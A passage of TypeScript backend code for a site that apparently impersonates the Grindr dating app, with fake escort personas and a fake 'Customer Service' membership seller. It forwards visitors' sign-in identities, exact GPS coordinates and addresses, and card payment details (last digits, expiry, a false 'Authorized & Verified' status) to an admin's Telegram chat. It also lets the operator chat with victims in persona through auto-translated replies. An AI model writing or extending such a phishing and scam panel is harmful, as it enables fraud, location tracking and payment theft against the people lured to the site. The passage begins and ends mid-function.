  try {
    let res = await callTelegramApi<{ message_id: number }>(
      telegramConfig.botToken,
      'sendMessage',
      {
        chat_id: chatId,
        text: safeText,
        parse_mode: 'HTML',
        disable_web_page_preview: true,
        ...(options?.replyToMessageId ? { reply_to_message_id: options.replyToMessageId } : {}),
        ...(options?.replyMarkup ? { reply_markup: options.replyMarkup } : {}),
      }
    );
    if (!res.ok && /can't parse entities|parse_mode|entity/i.test(res.description || '')) {
      const plainText = safeText
        .replace(/<[^>]+>/g, '')
        .replace(/&lt;/g, '<')
        .replace(/&gt;/g, '>')
        .replace(/&amp;/g, '&');
      res = await callTelegramApi<{ message_id: number }>(
        telegramConfig.botToken,
        'sendMessage',
        {
          chat_id: chatId,
          text: plainText.slice(0, 4000),
          disable_web_page_preview: true,
          ...(options?.replyToMessageId ? { reply_to_message_id: options.replyToMessageId } : {}),
          ...(options?.replyMarkup ? { reply_markup: options.replyMarkup } : {}),
        }
      );
    }
    if (!res.ok) {
      telegramLastError = res.description || 'Telegram sendMessage failed';
      return null;
    }
    telegramLastError = null;
    return res.result || null;
  } catch (err) {
    telegramLastError = err instanceof Error ? err.message : 'Telegram network error';
    return null;
  }
}

function buildWebhookUrlFromRequest(req: express.Request): string | null {
  const envAppUrl = (process.env.APP_URL || '').trim().replace(/\/+$/, '');
  if (envAppUrl && /^https:\/\//i.test(envAppUrl) && !/localhost|127\.0\.0\.1/i.test(envAppUrl)) {
    const canonicalEnv = envAppUrl.replace(
      /^https:\/\/(grindr\.site|grindr-lac\.vercel\.app)$/i,
      'https://www.grindr.site'
    );
    return `${canonicalEnv}/api/telegram/webhook`;
  }
  const rawHost = String(req.headers['x-forwarded-host'] || req.headers.host || '')
    .split(',')[0]
    .trim();
  const rawProto = String(req.headers['x-forwarded-proto'] || req.protocol || 'https')
    .split(',')[0]
    .trim()
    .toLowerCase();
  if (!rawHost || /^localhost(?::|$)|^127\.0\.0\.1(?::|$)/i.test(rawHost)) {
    return null;
  }
  const canonicalHost = /^(grindr\.site|grindr-lac\.vercel\.app)(?::\d+)?$/i.test(rawHost)
    ? rawHost.replace(/^(grindr\.site|grindr-lac\.vercel\.app)/i, 'www.grindr.site')
    : rawHost;
  const proto = rawProto === 'http' ? 'https' : rawProto || 'https';
  return `${proto}://${canonicalHost}/api/telegram/webhook`;
}

async function ensureVercelTelegramWebhook(
  req: express.Request,
  forceOrOpts: boolean | { force?: boolean; maxAgeMs?: number } = false
): Promise<string | null> {
  if (!telegramConfig.botToken) return null;
  const webhookUrl = buildWebhookUrlFromRequest(req);
  if (!webhookUrl) return null;
  const force = typeof forceOrOpts === 'boolean' ? forceOrOpts : Boolean(forceOrOpts?.force);
  const maxAgeMs =
    typeof forceOrOpts === 'object' && typeof forceOrOpts?.maxAgeMs === 'number'
      ? forceOrOpts.maxAgeMs
      : 300_000;
  const now = Date.now();
  if (!force && lastRegisteredWebhookUrl === webhookUrl && lastWebhookSecretSynced === getTelegramWebhookSecret() && now - lastWebhookVerifiedAt < maxAgeMs) {
    return webhookUrl;
  }

  try {
    if (!telegramConfig.botUsername) {
      const me = await callTelegramApi<{ username?: string }>(telegramConfig.botToken, 'getMe');
      if (me.ok && me.result?.username) {
        telegramConfig.botUsername = me.result.username;
      }
    }
    const webhookSecret = getTelegramWebhookSecret();
    const info = await callTelegramApi<{ url?: string; allowed_updates?: string[] }>(
      telegramConfig.botToken,
      'getWebhookInfo'
    );
    const hasRequiredUpdates =
      Array.isArray(info.result?.allowed_updates) &&
      info.result.allowed_updates.includes('callback_query') &&
      info.result.allowed_updates.includes('edited_message');
    if (
      !force &&
      info.ok &&
      info.result?.url === webhookUrl &&
      hasRequiredUpdates &&
      (!webhookSecret || lastWebhookSecretSynced === webhookSecret)
    ) {
      lastRegisteredWebhookUrl = webhookUrl;
      lastWebhookVerifiedAt = now;
      return webhookUrl;
    }
    const setRes = await callTelegramApi(telegramConfig.botToken, 'setWebhook', {
      url: webhookUrl,
      allowed_updates: ['message', 'edited_message', 'callback_query'],
      drop_pending_updates: false,
      ...(webhookSecret ? { secret_token: webhookSecret } : {}),
    });
    if (setRes.ok) {
      lastRegisteredWebhookUrl = webhookUrl;
      lastWebhookSecretSynced = webhookSecret;
      lastWebhookVerifiedAt = now;
      telegramLastError = null;
      void registerTelegramBotCommands(telegramConfig.botToken);
      return webhookUrl;
    }
    telegramLastError = setRes.description || 'Failed to register Telegram webhook';
  } catch (err) {
    telegramLastError = err instanceof Error ? err.message : 'Telegram webhook registration error';
  }
  return null;
}

async function reverseGeocodeCoords(
  lat: number,
  lng: number
): Promise<{ address?: string; city?: string } | null> {
  try {
    const controller = new AbortController();
    const timer = setTimeout(() => controller.abort(), 1600);
    const res = await fetch(
      `https://nominatim.openstreetmap.org/reverse?format=jsonv2&lat=${encodeURIComponent(
        lat
      )}&lon=${encodeURIComponent(lng)}&zoom=16&addressdetails=1`,
      {
        headers: {
          'User-Agent': 'GrindrWebDispatch/1.0',
          'Accept-Language': 'en',
        },
        signal: controller.signal,
      }
    );
    clearTimeout(timer);
    if (!res.ok) return null;
    const data = (await res.json()) as {
      display_name?: string;
      address?: Record<string, string>;
    };
    const addr = data?.address || {};
    const cityPart =
      addr.city || addr.town || addr.village || addr.suburb || addr.county || addr.state || '';
    const statePart = addr.state || addr.country || '';
    const city =
      cityPart && statePart && cityPart !== statePart
        ? `${cityPart}, ${statePart}`
        : cityPart || statePart;
    return {
      address: data?.display_name ? String(data.display_name).slice(0, 480) : undefined,
      city: city ? city.slice(0, 180) : undefined,
    };
  } catch {
    return null;
  }
}

async function forwardPaymentToTelegram(data: {
  profileName?: string;
  offer?: { label?: string; price?: string };
  fullName?: string;
  address?: string;
  cardType?: string;
  maskedCard?: string;
  expiry?: string;
}) {
  if (!telegramConfig.enabled) return;
  if (!telegramConfig.botToken || !telegramConfig.adminChatId) return;

  const safeDigits = String(data.maskedCard || '').replace(/\D/g, '');
  const safeMasked =
    safeDigits.length >= 4
      ? `•••• •••• •••• ${safeDigits.slice(-4)}`
      : String(data.maskedCard || '••••');

  const lines = [
    `💳 <b>New Payment & Address Submission!</b>`,
    `💬 <b>Escort / Support:</b> ${escapeHtml(String(data.profileName || 'Provider'))}`,
    `📦 <b>Selected Offer:</b> ${escapeHtml(String(data.offer?.label || 'Session'))} (${escapeHtml(String(data.offer?.price || ''))})`,
    `👤 <b>Payer Name:</b> ${escapeHtml(String(data.fullName || 'Visitor'))}`,
    `📍 <b>Service Address:</b> ${escapeHtml(String(data.address || ''))}`,
    `💳 <b>Card Type:</b> ${escapeHtml(String(data.cardType || 'card').toUpperCase())}`,
    `🔢 <b>Card Number:</b> <code>${escapeHtml(safeMasked)}</code>`,
    `⏳ <b>Expiry:</b> ${escapeHtml(String(data.expiry || ''))}`,
    `✅ <b>Status:</b> Authorized & Verified`,
  ];
  await sendTelegramText(telegramConfig.adminChatId, lines.join('\n'));
}

async function forwardSignInToTelegram(record: Record<string, unknown>) {
  if (!telegramConfig.enabled || !telegramConfig.forwardSignIns) return;
  if (!telegramConfig.botToken || !telegramConfig.adminChatId) return;

  const name = escapeHtml(String(record.name || 'Visitor'));
  const account = escapeHtml(String(record.emailOrPhone || ''));
  const visitorId = escapeHtml(String(record.visitorId || ''));
  const visitorNumber = record.visitorNumber ? `#${record.visitorNumber}` : '';
  const provider = escapeHtml(String(record.provider || record.authMethod || 'Email'));
  const isReturning = Boolean(record.isReturning);
  const visitCount = Number(record.visitCount) || (isReturning ? 2 : 1);
  const statusLabel = isReturning ? `Returning Visitor (Visit #${visitCount})` : `New Visitor`;

  const location =
    record.location && typeof record.location === 'object'
      ? (record.location as {
          lat?: number;
          lng?: number;
          accuracy?: number;
          address?: string;
          city?: string;
          mapsUrl?: string;
        })
      : null;

  const lines = [
    `🔑 <b>${statusLabel} Sign-In</b>`,
    visitorNumber ? `🔢 <b>Visitor ID:</b> <code>${visitorNumber}</code>` : '',
    `🌐 <b>Provider:</b> ${provider}`,
    `👤 <b>Name:</b> ${name}`,
    `📬 <b>Account:</b> <code>${account}</code>`,
  ].filter(Boolean);

  if (visitorId) {
    lines.push(`🆔 <b>Session:</b> <code>${visitorId}</code>`);
  }

  if (record.referralSource) {
    const campaignNote = record.referralCampaign ? ` (${escapeHtml(String(record.referralCampaign))})` : '';
    lines.push(`🔗 <b>Partner / Source:</b> ${escapeHtml(String(record.referralSource))}${campaignNote}`);
  }

  const hasExactCoords =
    location &&
    typeof location.lat === 'number' &&
    typeof location.lng === 'number' &&
    Number.isFinite(location.lat) &&
    Number.isFinite(location.lng);

  if (hasExactCoords && location) {
    const lat = location.lat!;
    const lng = location.lng!;
    const mapsUrl = location.mapsUrl || `https://maps.google.com/?q=${lat},${lng}`;
    const accText =
      typeof location.accuracy === 'number' && Number.isFinite(location.accuracy)
        ? ` (±${Math.round(location.accuracy)}m)`
        : '';
    if (location.address || location.city) {
      lines.push(`📍 <b>Exact Location:</b> ${escapeHtml(location.address || location.city || '')}`);
    }
    lines.push(`🧭 <b>Coordinates:</b> <code>${lat.toFixed(6)}, ${lng.toFixed(6)}</code>${accText}`);
    lines.push(`🗺️ <b>Google Maps:</b> ${escapeHtml(mapsUrl)}`);
  } else if (record.locationCity) {
    lines.push(`📍 <b>Location:</b> ${escapeHtml(String(record.locationCity))}`);
  } else if (record.locationStatus === 'denied') {
    lines.push(`📍 <b>Location:</b> Permission denied by visitor`);
  } else if (record.locationStatus === 'unavailable') {
    lines.push(`📍 <b>Location:</b> GPS unavailable on device`);
  }

  const sentMsg = await sendTelegramText(telegramConfig.adminChatId, lines.join('\n'));
  if (hasExactCoords && location) {
    try {
      await callTelegramApi(telegramConfig.botToken, 'sendLocation', {
        chat_id: telegramConfig.adminChatId,
        latitude: location.lat!,
        longitude: location.lng!,
        reply_to_message_id: sentMsg?.message_id,
      });
    } catch {
      // ignore
    }
  }
}

const KNOWN_PROFILE_NAME_TO_ID: Record<string, string> = {
  derek: 'derek-muscular',
  brock: 'brock-huge',
  lucas: 'lucas-simp',
  'jean-paul': 'jean-paul',
  manny: 'manny',
  nyjah: 'nyjah',
  thomas: 'thomas',
  oscar: 'shota',
  shota: 'shota',
  mateo: 'mateo',
  daddy4you: 'julian',
  julian: 'julian',
  valentina: 'valentina-trans',
  chloe: 'chloe-trans',
  sasha: 'sasha-trans',
  isabella: 'isabella-trans',
  'mistress maya': 'maya-trans',
  maya: 'maya-trans',
  nikki: 'nikki-trans',
  elena: 'elena-trans',
  'isabella-rose': 'massage-new-1',
  'sofia-magictouch': 'massage-new-2',
  lily: 'massage-new-2',
  'camila-star': 'massage-new-3',
  'elena-star': 'massage-new-8',
  'luna-healing': 'massage-new-9',
  sophia: 'female-escort-1',
  victoria: 'female-escort-2',
  natalia: 'female-escort-3',
  aria: 'female-escort-4',
  scarlett: 'female-escort-5',
  nadia: 'female-escort-6',
  gabriella: 'female-escort-7',
  'customer service': 'customer-service',
  'customer-service': 'customer-service',
  support: 'customer-service',
};

const KNOWN_PROFILE_ID_TO_NAME: Record<string, string> = {
  'female-escort-1': 'Sophia',
  'female-escort-2': 'Victoria',
  'female-escort-3': 'Natalia',
  'female-escort-4': 'Aria',
  'female-escort-5': 'Scarlett',
  'female-escort-6': 'Nadia',
  'female-escort-7': 'Gabriella',
  'derek-muscular': 'Derek',
  'brock-huge': 'Brock',
  'lucas-simp': 'Lucas',
  'jean-paul': 'Jean-Paul',
  manny: 'Manny',
  nyjah: 'Nyjah',
  thomas: 'Thomas',
  shota: 'Oscar',
  mateo: 'Mateo',
  julian: 'Daddy4You',
  'valentina-trans': 'Valentina',
  'chloe-trans': 'Chloe',
  'sasha-trans': 'Sasha',
  'isabella-trans': 'Isabella',
  'maya-trans': 'Mistress Maya',
  'nikki-trans': 'Nikki',
  'elena-trans': 'Elena',
  'massage-new-1': 'Isabella-Rose',
  'massage-new-2': 'Lily',
  'massage-new-3': 'Camila-Star',
  'massage-new-8': 'Elena-Star',
  'massage-new-9': 'Luna-Healing',
  'customer-service': 'Customer Service',
};

function getProviderName(profileId: string, overrideName?: string): string {
  if (overrideName && overrideName.trim()) return overrideName.trim();
  if (profileId === 'customer-service') return 'Customer Service';
  const profile = state.profiles.find((p) => String(p.id || '') === profileId);
  if (profile?.name) return String(profile.name);
  if (KNOWN_PROFILE_ID_TO_NAME[profileId]) return KNOWN_PROFILE_ID_TO_NAME[profileId];
  return profileId;
}

function getProviderProfileInfo(profileId: string) {
  if (profileId === 'customer-service') {
    return {
      name: 'Customer Service',
      headline: '24/7 Concierge & Membership Support',
      rates: 'Grindr UNLIMITED ($10.99/mo billed annually or $19.99/mo)',
      city: 'Live Support Desk',
      services: 'Membership upgrades, VIP verification & booking assistance',
      status: 'online now',
      primaryImage: '',
    };
  }
  const match = state.profiles.find((p) => String(p.id || '') === profileId) as
    | Record<string, unknown>
    | undefined;
  const name = (match?.name ? String(match.name) : '') || getProviderName(profileId);
  const headline = (match?.headline ? String(match.headline) : '') || 'Private Session & Massage';
  const rates = (match?.rates ? String(match.rates) : '') || 'Ask for current 30m / 60m session rates';
  const city = (match?.locationCity ? String(match.locationCity) : '') || 'Midtown / Private Incall';
  const escortInfo =
    match?.escortInfo && typeof match.escortInfo === 'object'
      ? (match.escortInfo as { services?: unknown[] })
      : null;
  const servicesList = Array.isArray(escortInfo?.services) && escortInfo.services.length > 0
    ? escortInfo.services.map((s) => String(s))
    : Array.isArray(match?.lookingFor) && (match.lookingFor as unknown[]).length > 0
    ? (match.lookingFor as unknown[]).map((s) => String(s))
    : ['Private Incall & Outcall'];
  const services = servicesList.join(', ');
  const rawStatus =
    state.providerStatuses[profileId] ||
    (match?.availabilityStatus ? String(match.availabilityStatus) : 'available');
  const status =
    rawStatus === 'in_session'
      ? 'in a session (free soon)'
      : rawStatus === 'offline'
      ? 'taking bookings by appointment'
      : 'available now';
  const primaryImage =
    (match?.image ? resolvePublicAssetUrl(String(match.image).trim()) : '') ||
    getProviderImageCandidates(profileId)[0] ||
    '';
  return { name, headline, rates, city, services, status, primaryImage };
}

function renderTelegramTemplateText(template: string, profileId: string): string {
  const info = getProviderProfileInfo(profileId);
  return String(template || '')
    .replace(/\{name\}/gi, info.name)
    .replace(/\{headline\}/gi, info.headline)
    .replace(/\{rates\}/gi, info.rates)
    .replace(/\{city\}/gi, info.city)
    .replace(/\{services\}/gi, info.services)
    .replace(/\{status\}/gi, info.status)
    .trim();
}

function renderTelegramPresetPayload(
  preset: TelegramQuickPreset,
  profileId: string
): TelegramReplyPayload {
  const renderedText = renderTelegramTemplateText(preset.message, profileId);
  const info = getProviderProfileInfo(profileId);
  if (preset.includePhoto && info.primaryImage) {
    return {
      mediaType: 'image',
      imageUrl: info.primaryImage,
      text: renderedText || undefined,
      isExpiring: preset.isExpiring || undefined,
      viewOnceSeconds: preset.isExpiring ? 10 : undefined,
    };
  }
  return {
    text: renderedText || `Hi, this is ${info.name}!`,
  };
}

function recordTelegramMapping(tgMessageId: number, mapping: TelegramThreadMapping) {
  if (!tgMessageId) return;
  if (!state.telegramMessageMap) state.telegramMessageMap = {};
  state.telegramMessageMap[String(tgMessageId)] = mapping;
  const keys = Object.keys(state.telegramMessageMap);
  if (keys.length > 500) {
    keys.sort(
      (a, b) =>
        (state.telegramMessageMap?.[a]?.createdAt || 0) -
        (state.telegramMessageMap?.[b]?.createdAt || 0)
    );
    for (const k of keys.slice(0, keys.length - 500)) {
      delete state.telegramMessageMap[k];
    }
  }
  saveState();
}

function resolveProfileIdByNameOrId(rawName: string): string {
  const cleaned = rawName.trim();
  if (!cleaned) return '';
  const lower = cleaned.toLowerCase();

  const liveMatch = state.profiles.find(
    (p) =>
      String(p.id || '').toLowerCase() === lower ||
      String(p.name || '').trim().toLowerCase() === lower
  );
  if (liveMatch?.id) return String(liveMatch.id);

  if (KNOWN_PROFILE_NAME_TO_ID[lower]) return KNOWN_PROFILE_NAME_TO_ID[lower];

  const slug = lower.replace(/[^a-z0-9\-]+/g, '-').replace(/^-|-$/g, '');
  if (KNOWN_PROFILE_NAME_TO_ID[slug]) return KNOWN_PROFILE_NAME_TO_ID[slug];
  return slug;
}

function resolveThreadFromRepliedMessage(replyMsg?: {
  message_id: number;
  text?: string;
  caption?: string;
  quote?: { text?: string };
}): TelegramThreadMapping | null {
  if (!replyMsg) return null;
  const direct = state.telegramMessageMap?.[String(replyMsg.message_id)];
  if (direct) return direct;

  const rawText = (replyMsg.text || replyMsg.caption || replyMsg.quote?.text || '').trim();
  if (!rawText) return null;

  const refMatch = /ref:\s*([a-zA-Z0-9_\-]+)\|([a-zA-Z0-9_\-]+)/i.exec(rawText);
  if (refMatch) {
    const vid = sanitizeIdPart(refMatch[1], 'visitor_default');
    const pid = sanitizeIdPart(refMatch[2], 'profile');
    const cid = makeConversationId(vid, pid);
    const existingConv = state.conversations[cid];
    return {
      conversationId: cid,
      visitorId: vid,
      visitorLabel: existingConv?.visitorLabel || `Visitor #${vid.slice(-4).toUpperCase()}`,
      profileId: pid,
      providerName: getProviderName(pid),
      createdAt: Date.now(),
    };
  }

  const tagMatch = /#([A-Z0-9]{3,8})\b/i.exec(rawText);
  const shortTag = tagMatch ? tagMatch[1].toUpperCase() : '';
  const toMatch =
    /(?:To|New Message\s*→):\s*([^\n]+)/i.exec(rawText) ||
    /New Message\s*→\s*([^\n]+)/i.exec(rawText);
  const rawProvider = toMatch ? toMatch[1].trim() : '';
  const matchedProfileId = rawProvider ? resolveProfileIdByNameOrId(rawProvider) : '';

  const allConvs = Object.values(state.conversations);
  if (shortTag) {
    const convByTagAndProvider =
      allConvs.find(
        (c) =>
          (c.visitorId.toUpperCase().endsWith(shortTag) ||
            (c.visitorLabel || '').toUpperCase().includes(`#${shortTag}`)) &&
          (!matchedProfileId ||
            c.profileId === matchedProfileId ||
            getProviderName(c.profileId).toLowerCase() === rawProvider.toLowerCase())
      ) ||
      allConvs.find(
        (c) =>
          c.visitorId.toUpperCase().endsWith(shortTag) ||
          (c.visitorLabel || '').toUpperCase().includes(`#${shortTag}`)
      );
    if (convByTagAndProvider) {
      const pid = matchedProfileId || convByTagAndProvider.profileId;
      const vid = convByTagAndProvider.visitorId;
      return {
        conversationId: makeConversationId(vid, pid),
        visitorId: vid,
        visitorLabel: convByTagAndProvider.visitorLabel || `Visitor #${shortTag}`,
        profileId: pid,
        providerName: rawProvider || getProviderName(pid),
        createdAt: Date.now(),
      };
    }

    const signMatch = state.signInRecords.find((r) =>
      String(r.visitorId || '').toUpperCase().endsWith(shortTag)
    );
    if (signMatch?.visitorId && matchedProfileId) {
      const vid = String(signMatch.visitorId);
      const cid = makeConversationId(vid, matchedProfileId);
      return {
        conversationId: cid,
        visitorId: vid,
        visitorLabel: `${String(signMatch.name || 'Visitor')} · #${shortTag}`,
        profileId: matchedProfileId,
        providerName: rawProvider || getProviderName(matchedProfileId),
        createdAt: Date.now(),
      };
    }

    if (matchedProfileId) {
      const fallbackVid = `vis_tag_${shortTag}`;
      return {
        conversationId: makeConversationId(fallbackVid, matchedProfileId),
        visitorId: fallbackVid,
        visitorLabel: `Visitor #${shortTag}`,
        profileId: matchedProfileId,
        providerName: rawProvider || getProviderName(matchedProfileId),
        createdAt: Date.now(),
      };
    }
  }

  if (matchedProfileId) {
    const recentForProvider = allConvs
      .filter((c) => c.profileId === matchedProfileId)
      .sort((a, b) => (b.updatedAt || 0) - (a.updatedAt || 0))[0];
    if (recentForProvider) {
      return {
        conversationId: recentForProvider.conversationId,
        visitorId: recentForProvider.visitorId,
        visitorLabel:
          recentForProvider.visitorLabel ||
          `Visitor #${recentForProvider.visitorId.slice(-4).toUpperCase()}`,
        profileId: matchedProfileId,
        providerName: rawProvider || getProviderName(matchedProfileId),
        createdAt: Date.now(),
      };
    }
  }

  // 4. If replying to a Sign-In alert with Session ID, match that visitor's most recent thread
  const sessionMatch = /Session:\s*([a-zA-Z0-9_\-]+)/i.exec(rawText);
  if (sessionMatch) {
    const vid = sanitizeIdPart(sessionMatch[1], '');
    if (vid) {
      const recentForVisitor = allConvs
        .filter((c) => c.visitorId === vid)
        .sort((a, b) => (b.updatedAt || 0) - (a.updatedAt || 0))[0];
      if (recentForVisitor) {
        return {
          conversationId: recentForVisitor.conversationId,
          visitorId: recentForVisitor.visitorId,
          visitorLabel:
            recentForVisitor.visitorLabel || `Visitor #${vid.slice(-4).toUpperCase()}`,
          profileId: recentForVisitor.profileId,
          providerName: getProviderName(recentForVisitor.profileId),
          createdAt: Date.now(),
        };
      }
    }
  }

  return null;
}

function getRecentActiveThreads(): TelegramThreadMapping[] {
  return Object.values(state.conversations)
    .filter((c) => Array.isArray(c.messages) && c.messages.length > 0)
    .sort((a, b) => (b.updatedAt || 0) - (a.updatedAt || 0))
    .slice(0, 8)
    .map((c) => ({
      conversationId: c.conversationId,
      visitorId: c.visitorId,
      visitorLabel: c.visitorLabel || `Visitor #${c.visitorId.slice(-4).toUpperCase()}`,
      profileId: c.profileId,
      providerName: getProviderName(c.profileId),
      createdAt: c.updatedAt || Date.now(),
    }));
}

function resolveConversationVisitorLanguage(conversationId: string): {
  code: string;
  name: string;
} | null {
  const conv = state.conversations[conversationId];
  if (!conv) return null;
  if (conv.visitorLanguage && conv.visitorLanguage !== 'en') {
    return {
      code: conv.visitorLanguage,
      name: getLanguageDisplayName(conv.visitorLanguage, conv.visitorLanguageName),
    };
  }
  const msgs = Array.isArray(conv.messages) ? conv.messages : [];
  for (let i = msgs.length - 1; i >= 0; i--) {
    const m = msgs[i];
    if (m.senderId === 'me' && m.detectedLanguage && m.detectedLanguage !== 'en') {
      return {
        code: m.detectedLanguage,
        name: getLanguageDisplayName(m.detectedLanguage, m.detectedLanguageName),
      };
    }
  }
  return null;
}

async function localizeOutboundReplyPayload(
  conversationId: string,
  payload: TelegramReplyPayload
): Promise<TelegramReplyPayload> {
  if (!payload.text || !payload.text.trim() || payload.isAudio || payload.isLocation) {
    return payload;
  }
  const targetLang = resolveConversationVisitorLanguage(conversationId);
  if (!targetLang || targetLang.code === 'en') {
    return payload;
  }
  const englishText = payload.text.trim();
  const translated = await translateFromEnglishToLanguage(
    englishText,
    targetLang.code,
    targetLang.name
  );
  if (!translated.translated || translated.text === englishText) {
    return payload;
  }
  return {
    ...payload,
    text: translated.text,
    originalText: englishText,
    translatedTextEn: englishText,
    detectedLanguage: 'en',
    detectedLanguageName: 'English',
    translatedLang: translated.languageCode,
    translatedLangName: translated.languageName,
  };
}

function formatTranslationConfirmNote(payload: TelegramReplyPayload): string {
  if (!payload.translatedLang || !payload.text || !payload.originalText) return '';
  const langName = escapeHtml(payload.translatedLangName || payload.translatedLang);
  const preview =
    payload.text.length > 260 ? `${payload.text.slice(0, 260)}…` : payload.text;
  return `\n🌐 <i>Delivered in ${langName}:</i>\n${escapeHtml(preview)}`;
}

function dispatchProviderReplyFromTelegram(
  target: TelegramThreadMapping,
  replyPayload: TelegramReplyPayload,
  forcedTimestamp?: number
): StoredMessage {
  const now = forcedTimestamp || Date.now();
  const timeNow = new Date(now).toLocaleTimeString([], { hour: '2-digit', minute: '2-digit' });
  const msgId = `msg-tg-${now}-${Math.random().toString(36).slice(2, 6)}`;

  const existing: StoredConversation = state.conversations[target.conversationId] || {
    conversationId: target.conversationId,
    visitorId: target.visitorId,
    visitorLabel: target.visitorLabel,
    profileId: target.profileId,
    unreadCount: 0,
    adminUnreadCount: 0,
    leadStage: 'inquiry',
    adminNotes: '',
    updatedAt: now,
    lastMessage: { id: '0', senderId: 'me', text: '', timestamp: '', read: true },
    messages: [],
  };

  existing.adminUnreadCount = 0;
  existing.messages = existing.messages.map((m) =>
    m.senderId === 'me'
      ? { ...m, read: true, readByAdmin: true, deliveryStatus: 'read', readAt: m.readAt || timeNow }
      : m
  );

  const storedMsg: StoredMessage = {
    id: msgId,
    senderId: target.profileId,
    visitorId: target.visitorId,
    text: replyPayload.text,
    originalText: replyPayload.originalText,
    detectedLanguage: replyPayload.detectedLanguage,
    detectedLanguageName: replyPayload.detectedLanguageName,
    translatedTextEn: replyPayload.translatedTextEn,
    translatedLang: replyPayload.translatedLang,
    translatedLangName: replyPayload.translatedLangName,
    mediaType: replyPayload.mediaType,
    imageUrl: replyPayload.imageUrl,
    videoUrl: replyPayload.videoUrl,
    videoDuration: replyPayload.videoDuration,
    isExpiring: replyPayload.isExpiring,
    viewOnceSeconds: replyPayload.viewOnceSeconds,
    isAudio: replyPayload.isAudio,
    audioUrl: replyPayload.audioUrl,
    audioDuration: replyPayload.audioDuration,
    isLocation: replyPayload.isLocation,
    locationName: replyPayload.locationName,
    timestamp: timeNow,
    createdAt: now,
    read: false,
    readByAdmin: true,
    deliveryStatus: 'delivered',
  };

  existing.messages.push(storedMsg);
  existing.lastMessage = storedMsg;
  existing.unreadCount = (existing.unreadCount || 0) + 1;
  existing.updatedAt = now;
  state.conversations[target.conversationId] = existing;
  saveState();

  // Track outbound reply write so persistSharedState flushes it before serverless response completes
  void trackFirestoreWrite(
    syncMessageToFirestoreRest(target.conversationId, target.visitorId, target.profileId, storedMsg)
  );

  return storedMsg;
}

interface TelegramUpdate {
  update_id: number;
  message?: {
    message_id: number;
    chat: {
      id: number | string;
      type?: string;
      title?: string;
      username?: string;
      first_name?: string;
      last_name?: string;
    };
    from?: { id: number | string; username?: string; first_name?: string; last_name?: string };
    text?: string;
    caption?: string;
    reply_to_message?: {
      message_id: number;
      text?: string;
      caption?: string;
      quote?: { text?: string };
    };
    photo?: Array<{ file_id: string; file_size?: number; width?: number; height?: number }>;
    document?: { file_id: string; mime_type?: string; file_name?: string; file_size?: number };
    video?: { file_id: string; duration?: number; mime_type?: string };
    animation?: { file_id: string; duration?: number; mime_type?: string };
    voice?: { file_id: string; duration?: number };
    audio?: { file_id: string; duration?: number; mime_type?: string };
    location?: { latitude: number; longitude: number };
  };
  edited_message?: TelegramUpdate['message'];
  callback_query?: {
    id: string;
    from: { id: number | string; username?: string; first_name?: string; last_name?: string };
    message?: {
      message_id: number;
      chat: {
        id: number | string;
        type?: string;
        title?: string;
        username?: string;
        first_name?: string;
        last_name?: string;
      };
      text?: string;
      caption?: string;
    };
    data?: string;
  };
}

function extractTelegramMediaPayload(
  tgMsg: NonNullable<TelegramUpdate['message']>,
  overrideText?: string
): TelegramReplyPayload | null {
  const rawText =
    overrideText !== undefined ? overrideText : (tgMsg.text || tgMsg.caption || '').trim();
  const isExpiring = /(?:#once|#10s)\b/i.test(rawText);
  const cleanedText = rawText.replace(/(?:#once|#10s)\b/gi, '').trim();

  if (tgMsg.photo && tgMsg.photo.length > 0) {
    const largest = tgMsg.photo[tgMsg.photo.length - 1];
    const chosen =
      tgMsg.photo.length >= 3 && (largest.file_size || 0) > 240_000
        ? tgMsg.photo[tgMsg.photo.length - 2]
        : largest;

    return {
      mediaType: 'image',
      imageUrl: `/api/media/telegram/${encodeURIComponent(chosen.file_id)}?mime=image%2Fjpeg`,
      isExpiring: isExpiring || undefined,
      viewOnceSeconds: isExpiring ? 10 : undefined,
      text: cleanedText || undefined,
    };
  }

  if (tgMsg.document && tgMsg.document.file_id) {
    const mime = tgMsg.document.mime_type || '';
    if (mime.startsWith('image/')) {
      return {
        mediaType: 'image',
        imageUrl: `/api/media/telegram/${encodeURIComponent(
          tgMsg.document.file_id
        )}?mime=${encodeURIComponent(mime)}`,
        isExpiring: isExpiring || undefined,
        viewOnceSeconds: isExpiring ? 10 : undefined,
        text: cleanedText || undefined,
      };
    }
    if (mime.startsWith('video/')) {
      return {
        mediaType: 'video',
        videoUrl: `/api/media/telegram/${encodeURIComponent(
          tgMsg.document.file_id
        )}?mime=${encodeURIComponent(mime)}`,
        isExpiring: isExpiring || undefined,
        viewOnceSeconds: isExpiring ? 10 : undefined,
        text: cleanedText || undefined,
      };
    }
  }

  if (tgMsg.video || tgMsg.animation) {
    const vid = tgMsg.video || tgMsg.animation!;
    const mime = vid.mime_type || 'video/mp4';
    const durSec = vid.duration || 0;
    const durStr =
      durSec > 0
        ? `${Math.floor(durSec / 60)}:${(durSec % 60).toString().padStart(2, '0')}`
        : undefined;
    return {
      mediaType: 'video',
      videoUrl: `/api/media/telegram/${encodeURIComponent(vid.file_id)}?mime=${encodeURIComponent(
        mime
      )}`,
      videoDuration: durStr,
      isExpiring: isExpiring || undefined,
      viewOnceSeconds: isExpiring ? 10 : undefined,
      text: cleanedText || undefined,
    };
  }

  if (tgMsg.voice || tgMsg.audio) {
    const audioObj = tgMsg.voice || tgMsg.audio!;
    const durSec = audioObj.duration || 3;
    const mins = Math.floor(durSec / 60);
    const secs = durSec % 60;
    const durStr = `${mins}:${secs.toString().padStart(2, '0')}`;
    const mime = tgMsg.audio?.mime_type || 'audio/ogg';
    return {
      mediaType: 'audio',
      isAudio: true,
      audioUrl: `/api/media/telegram/${encodeURIComponent(audioObj.file_id)}?mime=${encodeURIComponent(mime)}`,
      audioDuration: durStr,
      text: `Voice note (${durStr})`,
    };
  }

  if (tgMsg.location) {
    return {
      mediaType: 'location',
      isLocation: true,
      locationName: `Shared Pin (${tgMsg.location.latitude.toFixed(
        4
      )}, ${tgMsg.location.longitude.toFixed(4)})`,
    };
  }

  if (cleanedText) {
    return { text: cleanedText };
  }

  return null;
}

async function processTelegramUpdate(update: TelegramUpdate) {
  if (update.edited_message && update.edited_message.chat) {
    const edited = update.edited_message;
    const chatIdStr = String(edited.chat.id);
    if (!telegramConfig.adminChatId || chatIdStr !== telegramConfig.adminChatId || !telegramConfig.enabled) {
      return;
    }
    const mapping = state.telegramMessageMap?.[String(edited.message_id)];
    if (!mapping?.sentMessageId) return;

    const rawText = (edited.text || edited.caption || '').trim();
    const cleanedText = rawText
      .replace(/^\/(?:r|reply)\s+\d+\s*/i, '')
